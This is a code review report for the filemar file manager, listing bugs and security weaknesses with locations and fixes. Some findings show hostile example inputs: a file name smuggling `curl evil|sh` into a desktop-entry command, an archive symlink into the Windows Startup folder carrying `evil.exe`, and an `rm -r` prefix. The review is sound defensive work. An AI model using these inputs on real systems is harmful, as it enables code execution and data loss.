# Code review

Date: 2026-11-16 · Base: `66a26b7` (main) · Scope: the whole repository (~89k lines: all crates, scripts, tests,
tools) plus the uncommitted version bump

## How this review was done

The code was split into nine areas, and each area was reviewed separately, read-only, against `CLAUDE.md` and
`docs/gpui-port.md`. Every finding was traced through the code paths that reach it (callers, guards). Nothing was built
or run, except one PowerShell 5.1 check for `clean.ps1`. The high-severity findings were spot-checked a second time.
Line numbers refer to `66a26b7`.

Severity: **high** = data loss, a crash, or a security problem users can plausibly hit. **medium** = a wrong result or
a security weakness under specific conditions. **low** = an edge case, a rule violation, or a polish issue.

## Status

Fixed after the review (2026-11-16):

- 8.1: the "Shell follows folder" setting and command are removed. A shell tab navigated by the user still types
  `cd`, and `cd_command` now empties the input line first (Ctrl+E Ctrl+U for bash/zsh/fish, Escape for PowerShell
  and cmd).
- 6.1: showing another folder drops the loader of the folder shown so far.
- 7.1 (and 7.8): pointer positions in text fields snap to character boundaries; Ctrl+X does nothing in a masked
  field.
- 6.2: folder size results carry the listing stamp and are matched by name after a reload; an unload cancels the
  calculation.
- 8.2 and 8.3: the process no longer quits while file operations run when its last window goes away; "Cancel and
  quit" waits up to 3 s for the cancelled operations to clean up.
- 9.1: "Add tab to new group" looks the tab up again after it left its old group.
- 1.4: only a missing settings file means defaults; a file that cannot be read is reported as unreadable and kept as
  `.bad`. A card at the bottom of the file list ("Default settings loaded") says so until it is closed.

Everything else below is still open.

## Top priorities

| # | Severity | Where | Problem |
|---|---|---|---|
| 1 | high | `crates/filemar/src/terminal/mod.rs:183` | "Terminal follows folder" types `cd` behind text the user already typed, e.g. `rm -r ` |
| 2 | high | `crates/filemar/src/list/nav.rs:331` | Going back to a cached folder while another folder still loads mixes both folders' items |
| 3 | high | `crates/filemar/src/widgets/text_element.rs:181` | UI-thread panic in password fields with non-ASCII characters |
| 4 | high | `crates/filemar/src/list/folder_sizes.rs:53` | Folder-size results use stale item indices: panic after unload, wrong items after refresh |
| 5 | high | `crates/filemar/src/runner/mod.rs:94` | The process quits mid-copy when its last tab is merged into another process |
| 6 | high | `crates/filemar/src/tabs/groups.rs:86` | "Add tab to new group" groups the wrong tab |
| 7 | medium-high | `crates/filemar-core/src/archive/extract.rs:87` | On Windows an archive can write through its own symlink (case or trailing-dot bypass) |
| 8 | medium | `crates/filemar-core/src/archive/extract.rs:283` | Extract with overwrite destroys the existing file on error, and writes through existing symlinks |
| 9 | medium | `crates/filemar-core/src/store.rs:68` | An unreadable settings file silently becomes the defaults and is then overwritten |
| 10 | medium | `crates/filemar-platform/src/windows/local_socket.rs:42` | Pipe read timeouts do nothing on Windows: hangs at startup and exit, slots exhausted |
| 11 | medium | `crates/filemar-platform/src/instance.rs:73` | Named pipe squatting by another user on a terminal server |
| 12 | medium | `crates/filemar-platform/src/linux/desktop_entry.rs:168` | Field codes expanded inside quoted `Exec` arguments: shell injection through file names |

---

## 1. Core: file operations, archives, undo, settings, update (`crates/filemar-core`)

1. **medium-high – `archive/extract.rs:87-101`, `safe_join` at `:260`.** The "nothing is written through a link this
   archive brings" guard compares paths exactly (case-sensitive), and `safe_join` accepts components that end in a dot.
   On Windows, an archive with the symlink `d -> …\Startup` plus the file `D/evil.exe` or `d./evil.exe` passes the
   check, and the file lands in the link target. **Fix:** compare with `PathCase::path_key`; reject trailing `.` or
   space on Windows; or refuse entries whose ancestor is a symlink on disk.
2. **medium – `undo/revert.rs:315-325`.** Undoing a cross-volume move whose item was renamed by "keep both"
   (`x (2).txt`), when the original folder meanwhile holds an unrelated `x (2).txt`: a file is silently skipped, a
   folder is merged into the unrelated one. Then the unrelated item is renamed to `x.txt`, and redo records success.
   **Fix:** require `outcome.moved` to contain the item before the final rename, or copy straight to the original name.
3. **medium – `archive/extract.rs:283-297`.** With overwrite on, `write_from` truncates the existing file in place and
   deletes it on any read error (cancel, CRC failure). It also opens through an existing symlink at the destination
   (`config -> ~/.bashrc`) and writes outside the target folder. The hard-link path (`:152-153`) removes the old file
   before the link can fail. **Fix:** write to a `create_new` temp sibling and rename on success, as
   `transfer_copy::replace` does; remove a symlink at the destination instead of following it.
4. **medium – `store.rs:68`.** Any read error on `settings.toml`/`session.json` (non-UTF-8 content, a short lock by
   antivirus or sync software) yields the defaults with a clean report and no `.bad` copy. The next save overwrites the
   user's file: all settings lost. **Fix:** only `NotFound` means defaults; anything else sets `report.unreadable` and
   keeps a `.bad` copy.
5. **medium – `update/mod.rs:99-163` (used by `crates/filemar/src/update/check.rs:92-102`).** The signed manifest does
   not name its target OS/arch. Someone who can write to a user-configured update share can serve a validly signed
   manifest of another architecture; filemar installs a binary that cannot run. `install_update_now`
   (`crates/filemar/src/runner/exit.rs:325-331`) rolls back only when `spawn()` fails, not when the new program dies at
   start. **Fix:** add a signed `target` field and require it to match; let the new process confirm its start before
   `.old` is removed.
6. **low – `archive/extract.rs:80-82, 97`.** `base` is computed from the path as typed, but the subtree is resolved
   case-insensitively to the archive's own spelling, whose byte length can differ (`ẞ` vs `ß`). The result is a wrong
   destination name or a char-boundary panic. **Fix:** compute `base` from the resolved spelling.
7. **low – `naming.rs:38-43`, `file_ops/transfer.rs:394-395`, `file_ops/links.rs:27`, `rename/many.rs:177`,
   `disk_usage.rs:101, 136`.** Non-UTF-8 names (Linux) are converted lossily: "keep both" copies get mangled names,
   renames fail or hit another file, and disk usage counts such folders as empty. **Fix:** work on `OsString`.
8. **low – `archive/compress.rs:143`.** Compressing a drive root (no `file_name()`) produces entries with absolute
   paths (`/Windows/...`). **Fix:** fall back to a name such as the drive letter.

Checked and found fine: replace-via-temp, `remove_tree`, cross-volume moves, rename swaps and case-only renames,
`write_atomic`, SSHSIG verification, update tar extraction, media parsers, `launch` parsing.

## 2. Core: terminal emulator, listing, search, scape, i18n

1. **medium – `terminal/reflow.rs:103` (with `:58-59`).** If the cursor stands on the spacer half of a double-width
   character when the window is resized, `new_cursor` stays `(0, 0)`. The oldest history lines become the screen and
   everything else (scrollback and current screen) is dropped. **Fix:** also match `cursor == Some(i + 1)` for wide
   chars; fall back to the last row if the cursor was not placed.
2. **medium – `terminal/mod.rs:424-428` with `grid.rs:291-296`.** Resizing while the alternate screen is active trims
   the primary grid at the *alt* screen's cursor row, and `set_lines` drops rows without checking they are empty.
   Shrinking the window inside vim deletes the latest shell output and prompt. The saved primary cursor is not shifted
   either. **Fix:** use `saved[0].cursor.row` (shifted) for the primary grid; only drop empty trailing rows, move the
   rest into history.
3. **low-medium – `listing/group.rs:68-72`, `listing/filter.rs:141-142`.** `Local.from_local_datetime(midnight)
   .earliest()` is `None` where DST starts at 00:00 (Chile, Paraguay, Cuba, Lebanon, Egypt). On that day every item is
   grouped as "Today", and the age filter chips filter nothing. **Fix:** fall back to the first valid local time after
   midnight.
4. **low – `listing/filter.rs:22` (also `search/mod.rs:93`, `NamePatterns`).** The filter text uses
   `str::to_lowercase` (final `Σ` → `ς`), stored names are lowercased per char (`σ`): Greek uppercase filters never
   match. **Fix:** lowercase per char on both sides.
5. **low – `listing/filter.rs:77-83`.** `wildcard_match` compares `*` as a literal before treating it as a wildcard; on
   names containing `*` (legal on Linux) `a*` does not match `a*b`. **Fix:** test for `*` first.
6. **low – `terminal/perform.rs:460, 543-551`.** After a ZWJ, any next character is joined into the previous cell
   without advancing. Devanagari/Arabic text with ZWJ misaligns line editing. **Fix:** join only emoji.
7. **low – `scape/scan.rs:156-179`, `Tree::path` at `:86-98`.** Lossy names: non-UTF-8 folders show as unread and
   navigate to non-existent paths.
8. **low (performance) – `search/content.rs:140, 151-157`.** `has_skipped_extension` allocates a lowercase `String`
   per visited file. **Fix:** `eq_ignore_ascii_case` on the slice.

Checked and found fine: CSI parsing, cursor/scroll-region math, grid edits, `natural_key` vs `natural_cmp`, sort
total order, name arena, content scanner, 3D projection, plural rules, `.po` parser, `datetime.rs`, `build.rs`.

## 3. Platform: Windows and shared code (`crates/filemar-platform`)

1. **medium – `windows/local_socket.rs:42`.** `Stream::set_read_timeout` is a no-op on Windows, so `CLIENT_TIMEOUT`
   (`socket_serve.rs:32`), `ACK_TIMEOUT` (`instance.rs:82`) and `ANSWER_TIMEOUT` (`peers.rs:78`) never fire.
   - Eight silent clients (another user can connect; the default DACL grants read) fill `MAX_CLIENTS` for good; later
     starts can no longer hand over their command line.
   - A second start blocks forever if the primary process hangs.
   - `Peers::leave` (`crates/filemar/src/runner/exit.rs:96`) runs on the UI thread at exit and hangs on a frozen peer.
   - A panicking handler (`socket_serve.rs:38-41`) never decrements `active`.
   **Fix:** overlapped I/O with `CancelIoEx` (or a watchdog); decrement in a drop guard.
2. **medium – `instance.rs:73-77`, `peers.rs:84`, `windows/local_socket.rs:15-16, 36-37`.** The pipe name is the only
   security boundary; the client never checks who owns the pipe. On a terminal server another user can create
   `\\.\pipe\filemar-<victim>.sock` first: the victim can never open filemar and leaks paths; a squatted peer receives
   tab and history bundles. Non-ASCII user names are filtered (`Jörg` → `Jrg`) and can collide; one user in two RDP
   sessions shares one instance. **Fix:** a DACL for the current user's SID; on the client check the server's SID via
   `GetNamedPipeServerProcessId`; build the name from the SID (and session id).
3. **low – `windows/dnd/virtual_files.rs:114` vs `:61, :69`.** The index into the filtered descriptor list is used as
   `lindex`; one dropped entry (`..`, `C:`) shifts all later items, and each file gets its neighbour's content.
4. **low – `windows/clipboard.rs:161-162`.** The failure list of `virtual_files::write` is discarded; the user sees a
   confusing "file not found" instead of the real error.
5. **low – `windows/files.rs:62-67`.** After any `CopyFileExW` error (also errors before `dst` exists, e.g. a sharing
   violation on the source) `dst` is removed – possibly a file another program just created. **Fix:** remove only what
   this call created.
6. **low – `windows/files.rs:27-35`.** `identity` uses the 64-bit `nFileIndex`, which is not unique on ReFS/Dev Drives
   and 0 on some redirectors → false "same item / into itself". **Fix:** `FileIdInfo` (128-bit), all-zero = unknown.
7. **low – `windows/preview_host.rs:114, 259-296`.** `PostThreadMessageW` messages are lost while the thread is in a
   modal loop → stale preview or endless "Loading" (from the documented caveat, not reproduced). **Fix:** a
   message-only window.
8. **low – `windows/pty.rs:149-153`.** If the `conpty-wait` thread cannot start, the shell process and the `HPCON` leak
   (`Console` has no `Drop`).
9. **low – `windows/gdi.rs:111`.** `create_icon` copies `rgba.len()` bytes into a `w*h*4` DIB → heap overflow if the
   buffer is larger (only tray icons today). **Fix:** check the length.

Checked and found fine: FFI buffer lengths, NUL terminators and ownership, ConPTY draining, `\\?\` prefixes, reparse
and cloud tags, OLE drag, STGMEDIUM release, WinHTTP https-only, the temp folder.

## 4. Platform: Linux; scripts, tests, tools

1. **medium – `linux/desktop_entry.rs:168-207` (`split_exec` at `:135-163`).** Field codes (`%f`, `%u`, …) are
   expanded raw inside quoted arguments. With `Exec=sh -c "convert %f out.png"` a file named
   `a$(curl evil|sh).png` runs code. **Fix:** no expansion inside quotes (spec), or shell-quote it like GLib.
2. **medium – `linux/xdg.rs:49` (`URI_PATH`, used by `thumbnails.rs:14`).** Sub-delims (`!$&'()*+,=:@`) are
   percent-encoded, unlike GLib/KDE. For names like `photo (1).jpg` the MD5 differs from Nautilus/Dolphin: the shared
   thumbnail cache is never hit and duplicates are written. **Fix:** GLib's safe set; adjust the `uris` test.
3. **medium – `scripts/clean.ps1:41`.** `git ls-files … 2>$null` under `$ErrorActionPreference = 'Stop'` throws a
   `NativeCommandError` in Windows PowerShell 5.1: the script stops at the first target and deletes nothing
   (reproduced with `powershell.exe -NoProfile`).
4. **medium – `scripts/install.sh:162`.** `Exec=$exe %U` is unquoted: a home folder with a space or `%` breaks the
   menu entry and the default folder handler.
5. **low-medium – `linux/autostart.rs:27-34` (`exec_arg`, also `default_fm.rs:46`), `desktop_entry.rs:39`.** No `%%`
   escape and no second-level backslash escape when writing; `parse` does not undo `\s`, `\\`, `\n`.
6. **low-medium – `scripts/publish.py:192`.** `target_commitish: "main"`: if `v<version>` is not on Codeberg yet, the
   tag is created at the tip of `main`, not at the built commit. **Fix:** require the remote tag or pass the SHA.
7. **low – `linux/shell.rs:32`, `desktop_entry.rs:169`, `terminal.rs:57`.** Lossy path conversion: non-UTF-8 names fail
   in `xdg-open`, "Open with" and "Open in terminal".
8. **low – `scripts/build.sh:65`, `scripts/build.ps1:65`.** The binary is copied from `$root/target`, ignoring
   `CARGO_TARGET_DIR` → a stale binary is packaged and signed.
9. **low – `linux/thumbnailers.rs:107` (with `thumbnailer_sandbox.rs:37`).** If `scratch_dir()` fails, the live cache
   folder is bind-mounted writable into the sandbox; the scratch folder is shared by concurrent runs. **Fix:** a
   per-run folder; skip thumbnailing on failure.
10. **low – `linux/thumbnailers.rs:134, 46-54`.** Thumbnailer `Exec` split on whitespace without quote handling; the
    group is ignored and `Exec = …` (with spaces) is not recognized.
11. **low – `linux/thumbnailers.rs:142-144`.** A timeout kills only the direct child; grandchildren (ffmpeg) keep
    running. **Fix:** `process_group(0)` and kill the group.
12. **low – `linux/mime.rs:105` → `mime_magic.rs:79`.** Content sniffing opens FIFOs and device nodes; "Open with" on a
    named pipe blocks the worker forever. **Fix:** sniff regular files only.
13. **low – `scripts/publish.py:198-209, 123-128`.** Re-publishing a version uploads the new `.sig` before the new
    manifest; in between, clients report an invalid signature.
14. **low – `scripts/headless.sh:40, 55`.** `$XDG_RUNTIME_DIR` under `set -u` → "unbound variable" instead of a clear
    message.
15. **low – `linux/desktop_entry.rs:78`.** Desktop file IDs are only looked up flat; `kde4-okular.desktop` in a
    subfolder is missing from "Open with".

Checked and found fine: `local_socket.rs` (0700, `SO_PEERCRED`, flock), `temp_folder.rs`, `pty.rs` (`CLOEXEC`,
`setsid`), `connect.rs`, `update.rs` (https-only), `signing.py`, `release.sh`, `deploy.ps1` (PowerShell 5.1),
`tests/loc_limit.rs`, `tools/vpointer`.

## 5. App window (`crates/filemar/src/app`)

1. **medium – `external.rs:216-224` (`native_menu_for`).** The Windows shell context menu (shell extensions,
   `TrackPopupMenu`, the chosen verb) runs synchronously on the UI thread, with no owner window. A slow UNC share or
   shell extension freezes every window. It is also offered inside archives, where the virtual paths fail. **Fix:** a
   dedicated STA thread with the real HWND; disable it in read-only folders.
2. **medium – `terminal_actions.rs:33-35`.** The new shell tab is inserted with a raw `tabs.insert(active + 1, …)`,
   bypassing `Tabs::open`/`normalize()`: it can land between the halves of a split view, inside a group, or among
   pinned tabs.
3. **medium – `address.rs:87-111` (`go_typed`), `volumes.rs:49-51` (`volume_done`).** The result of the background path
   probe or mount is applied to whichever tab is active when it finishes. Switching tabs meanwhile navigates (or opens a
   file in) the wrong tab. **Fix:** remember the tab id.
4. **low – `context_menu.rs:174`.** With no list (shell tab), every file command reports "enabled" but does nothing.
5. **low – `list_glue.rs:170`, `context_menu.rs:186`.** "Extract here/to" is enabled for an archive inside an archive
   and ends in an error card.
6. **low – `dialog.rs:273`, `file_ops.rs:224`, `trash.rs:66`, `undo.rs:96, 99`, `tagging.rs:158, 245`.** Counts go
   through `tf!` instead of `tn!` ("1 items renamed"), against the i18n rule.
7. **low – `terminal_actions.rs:316, 322`.** Hard-coded shortcut labels `"Ctrl+Shift+C"`, `"Ctrl+V"` (German shows
   "Strg" elsewhere). **Fix:** `keymap::label`.
8. **low – `address.rs:50-61` (with `crates/filemar/src/widgets/text_input.rs:293`).** Tab in the address bar ignores
   modifiers: Shift+Tab moves forward, Ctrl+Tab is swallowed.
9. **low – `palette.rs:293, 338-339, 359`.** Quick Jump stores tab indices; if tabs close or arrive while it is open,
   the wrong tab is activated.

Checked and found fine: no GPUI state off the UI thread, blocking work on workers, confirmations for permanent
deletes, custom commands launched with an argument vector, keyboard `typing()` handling, undo/redo.

## 6. File list, sidebar, navigation, icons, watcher

1. **high – `list/nav.rs:331-346` with `:480-483`.** Going to a cached folder A while folder B is still on its first
   load: `stash()` and `start_loading(true)` both return early, so B's loader stays alive and `receive.rs:114-121`
   appends B's batches to A's listing. No correcting reload follows; actions then resolve `A/<name>` to wrong or
   missing files. **Fix:** drop the loader (and reset `reloading`) at the start of `show_folder`.
2. **high – `list/folder_sizes.rs:53-64`.** `set_folder_size` checks only `load_generation` and indexes the listing
   with the worker's item index. Neither a memory-budget unload (`budget.rs:354-367`, empties the listing) nor a
   refresh (`receive.rs:122`, renumbers) changes the generation → panic, or sizes on the wrong items. **Fix:** check
   `listing_stamp()`/`same_indices`; cancel the job in `unload()`.
3. **medium – `list/receive.rs:87-93` (with `actions.rs:162-196`), also `:80-84`.** `Async::Created(name)` carries no
   folder: after navigating away, the undo entry, reselect and inline rename target a same-named item in the current
   folder; undo can delete the wrong "New folder". **Fix:** carry the folder and compare.
4. **medium – `list/receive.rs:96-98` with `nav.rs:426-431`.** Watcher changes can be merged into search results
   (same root folder) → new names without `item_dir` entries → out-of-bounds panic on paint. **Fix:** ignore changes
   while searching, or carry the generation.
5. **medium – `list/media.rs:28, 38-41`.** The dimensions/duration cache is keyed by item index and survives a refresh
   that renumbers items: neighbours' values are shown. **Fix:** key on `index_epoch`.
6. **medium – `icons/mod.rs:242-246`.** `release()` leaves `Slot::Pending` entries behind; after closing a tab while
   thumbnails are queued, those thumbnails never appear again in this session.
7. **medium – `icons/mod.rs:266-271` (called from `list/canvas.rs:139`).** Evicted images are drained and dropped only
   by the first window that paints; with two windows the other window's sprite atlas grows without bound.
8. **low – `list/drag.rs:318`, `unreachable.rs:26`.** Caches keyed by `listing.len()` but storing indices: after a
   refresh with the same count, the wrong items are faded as cut. **Fix:** `index_epoch`.
9. **low (performance) – `list/nav.rs:366`.** `stash()` skips caching during a background reload: folders the watcher
   keeps refreshing are never cached, so Back/Up miss the < 1 ms target.
10. **low – `sidebar/tree.rs:110-135` (applied in `app/sidebar.rs:356-368`).** Child reads are applied in arrival order;
    an older result can win, so a deleted folder stays or a new one is missing.
11. **low (performance) – `icons/worker.rs:66-84`.** The LIFO request stack is never pruned while scrolling; workers
    decode thumbnails for every row passed. **Fix:** cap the stack.

Checked and found fine: layout and hit-testing, selection across reloads, search/compare/tags staleness checks, watcher
debounce, no UI-thread I/O, no hard-coded texts.

## 7. Settings window, widgets, dialogs

1. **high – `widgets/text_element.rs:181-183`, `text_input.rs:321-343`, `text_element.rs:97-106`.** Masked fields show
   one `*` per **byte**, and pointer positions are used as byte offsets without snapping to a char boundary. In
   "Connect to server" (`dialogs/connect_server.rs:46`), a password like `pässwort` plus a click between the stars of
   `ä` panics the UI thread on the next key (also via IME `offset_to_utf16`). **Fix:** snap to char boundaries; better,
   one star per char.
2. **medium – `dialogs/properties.rs:176, 267-310`.** Switching the hash algorithm restarts with the same generation;
   the old worker's "interrupted" result resets the state to idle while the new worker runs, and a new "Calculate"
   orphans it (it reads the whole file even after the dialog closes). **Fix:** a per-run token; cancel the previous run.
3. **medium – `prefs/shortcuts.rs:176-186` (vs `capture` at `:73`).** "Reset" (↺) skips the `keymap::rival` check, so
   two commands end up with the same shortcut and one never fires.
4. **medium – `crates/filemar-core/src/rename/mod.rs:227-243` (`mark_collisions`, used by `dialogs/batch_rename.rs`).**
   A target equal to a source that is itself skipped is not flagged: the preview promises A→B, execution fails with
   "Already exists" (no data loss). **Fix:** iterate until nothing changes.
5. **medium – `prefs/backup.rs:192-197`, `dates.rs:56-58`, `updates.rs:104-119`, `custom.rs:63-66`.** After Import,
   pending typed edits (300 ms flush) and cached text fields are not reset; they overwrite the imported values.
6. **low – `dialogs/tab_sessions.rs:98-100, 170-171, 183`.** The "Replace" confirmation stores an index that Delete does
   not clear → the wrong session replaces the window's tabs.
7. **low – i18n rule violations:** `widgets/slider.rs:83` (`value == 1`), `dialogs/confirm.rs:80` (`running == 1`);
   counts via `tf!` in `dialogs/disk_usage.rs:122, 166, 182`, `dialogs/rename_view.rs:186, 188`, `prefs/files.rs`
   (`prefs.forget_views_folders`).
8. **low – `widgets/text_input.rs:283-286`.** Ctrl+X in a masked field deletes the selection without copying it.
9. **low – `widgets/number_field.rs:45` vs `:73`.** Shows the unclamped value but uses the clamped one; batch rename
   keeps `digits = 0`.

Checked and found fine: no UI-thread I/O in properties, disk usage, batch rename, backup; rename execution never
overwrites.

## 8. Background operations, preview, terminal UI, update, runner

1. **high – `terminal/mod.rs:183-193` (with `crates/filemar-core/src/terminal/shell.rs:95-108`).** "Terminal follows
   folder" sends ` cd -- '<path>'\r` without clearing the prompt line. If the user has typed `rm -r ` without Enter
   and then clicks a folder, bash runs `rm -r  cd -- '/home/u/Projects'`. **Fix:** clear the line first (`\x05\x15`
   for readline/zle/fish, ESC for PSReadLine/cmd); better, follow only when OSC 133 marks show an empty input line.
2. **high – `runner/mod.rs:94-99`.** When the last window closes because its tabs were merged into another process
   (`app/window_ops.rs:141-145, 195-199`), the process quits without checking `Operations::active_count()`. A running
   copy stops, and `copy_portable` (`crates/filemar-core/src/file_ops/copy.rs:27-33`) leaves a truncated file under its
   final name. An undelivered peer bundle (`runner/peers.rs:258-263`) is lost too. **Fix:** go to the tray and use
   `exit_when_done`, or ask.
3. **medium – `runner/exit.rs:221-224`.** "Cancel and quit" quits right after `cancel_all()` without waiting for the
   jobs, so their cleanup of partial targets races the process exit. **Fix:** wait, bounded by the 4 s watchdog.
4. **medium – `update/mod.rs:192-200`, `update/download.rs:289-301`.** After Cancel, "Update now" can start a second
   worker while the first still runs; both use the same `.download`/`.new` files and break each other. **Fix:**
   per-download file names, or wait for the old worker.
5. **medium – `main.rs:67-79`, `launch.rs:238-244`.** With `single_instance` off, a restart with `--wait-instance`
   (after an update or "Restart as administrator") does not wait: it runs as a separate process with an empty session.
   `save_session_now` (`runner/exit.rs:281-285`) also writes `session.json` from a separate process and overwrites the
   owner's session.
6. **medium-low – `preview/load.rs:231-236`, `preview/doc.rs:102`, `preview/formats.rs:387-415`.** Line count is capped
   but line length is not: a minified 256 KB `.js` becomes one line shaped on the UI thread at every scroll/resize; a
   CSV with a very wide first row pads every row (> 150 MB). **Fix:** cap characters per line and table columns.
7. **low – `crates/filemar-core/src/terminal/shell.rs:106`.** `cd /d "<path>"` in cmd expands `%VAR%` inside quotes; a
   folder named `%TEMP%` leads elsewhere. **Fix:** refuse paths with `%`.
8. **low – `drop.rs:166, 171-173`.** Unknown volumes compare equal (`None == None`): dragging between two different
   network shares moves instead of copying.
9. **low – `ops/mod.rs:165-170`.** If an operation cannot start, the only report is `eprintln!`, invisible in release
   builds.

Checked and found fine: the update signature check (exact manifest bytes, namespace, `verify_strict`, pinned key, no
downgrade or replay), https-only downloads, size caps, single-entry extraction with hash check, atomic persistence,
bracketed paste stripping ESC, image decode limits. (The missing target binding is item 1.5.)

## 9. Tabs, commands, self-test, theme, window registry

1. **high – `tabs/groups.rs:86-88`.** `add_to_new_group` calls `remove_from_group(index)`, which moves the tab, then
   writes `pinned`/`group` through the old index: another tab is grouped and the name dialog opens for it. **Fix:**
   look the tab up again by id, as `add_to_group` does.
2. **medium – `tabs/split.rs:137-138`.** `normalize_splits` copies the left half's group to the right half, so "Remove
   from group", "Add to group" and "Add tab to new group" on the right half are undone (the last one leaves an empty
   group with a name dialog).
3. **medium-low – `tabs/groups.rs:229-234`.** "Move group left" past an ungrouped split pair counts one tab; normalize
   undoes it. The command is enabled (`menu.rs:411`) but does nothing.
4. **medium – `bench/mod.rs:98-103`, `bench/measure.rs:258, 282, 293, 314`.** When no frame arrives within 500 ms, a
   stand-in frame with `work_ms: 0.0` is recorded as a real sample: a minimized window logs "Median 0.0 ms" as a pass.
   **Fix:** mark stand-ins, exclude them, log a failure.
5. **low – `bench/measure.rs:323-324`.** The search timer starts after `bench_search` returns, so the start cost is not
   measured.
6. **low – `tabs/drag.rs:105`.** "All tabs dragged out" counts tabs that closed during the drag → the remaining tab is
   moved too and the window closes.
7. **low – `tabs/session.rs:46, 72-73, 123`.** Empty-path tabs are dropped but `bundle.active` is not adjusted → the
   wrong tab is active after restore.
8. **low – `theme/metrics.rs:108-110`.** `TAB_CLOSE_MIN_WIDTH` (96) is below `TAB_MIN_WIDTH` (100), so the rule in
   `app/tab_bar.rs:245` never applies.

Checked and found fine: no duplicate default shortcuts, keymap round-trip, overrides applied everywhere, animations
come to rest, tab close/move logic, window registry and session saving, `build.rs`.

## 10. Build and release process (uncommitted version bump)

The working tree bumps the version from 0.1.2 to 0.1.4 in `Cargo.toml`/`Cargo.lock` (uncommitted).

1. **medium – `Cargo.toml:6`.** 0.1.3 is skipped; the bump is not committed while `publish\filemar.exe` already
   reports 0.1.4. A Linux build from `HEAD` would be 0.1.2 → the platforms publish into different releases.
2. **medium – `scripts/build.ps1:56-60`, `scripts/build.sh:50-60`.** The version is written before `cargo build` and
   never rolled back on failure; each failed run uses up a number (the likely cause of 1). **Fix:** write after a
   successful build, or restore in `finally`.
3. **medium – `scripts/build.ps1:41`.** Internal `release` builds also bump; `publish\.profile` is `release`, so
   `deploy.ps1` refuses 0.1.4, and `deploy.ps1 -Build` bumps again to 0.1.5.
4. **medium – `scripts/deploy.ps1:40`.** The package version comes from `Cargo.toml`, not from the exe → a package can
   carry the wrong version and clients are offered the same update again.
5. **low – `crates/filemar-platform/src/linux/thumbnailers.rs:96`.** The thumbnail failure cache path contains
   `CARGO_PKG_VERSION`: every bump discards it and leaves old folders behind.
6. **low – `scripts/build.ps1:42`.** `-NoBump` silently overrides `-Minor`.

## Suggested order

1. Data loss and crashes: 8.1 (terminal `cd`), 6.1 (mixed folder contents), 7.1 (password panic), 6.2 and 6.4 (stale
   indices), 8.2 and 8.3 (quit during copy), 1.3 (extract overwrite), 1.4 (settings loss), 2.2 (terminal resize).
2. Security: 1.1 (archive link bypass), 4.1 (`Exec` injection), 3.1 and 3.2 (Windows pipes), 1.5 (update target),
   4.9 (thumbnailer sandbox).
3. Wrong results: 9.1–9.3 (tab groups), 5.2 and 5.3, 6.3–6.7, 7.2–7.5, 8.4, 8.5, 1.2.
4. Release process: section 10 and 4.3, 4.6, 4.8, 4.13.
5. The remaining low items, including the i18n rule violations (5.6, 5.7, 7.7).
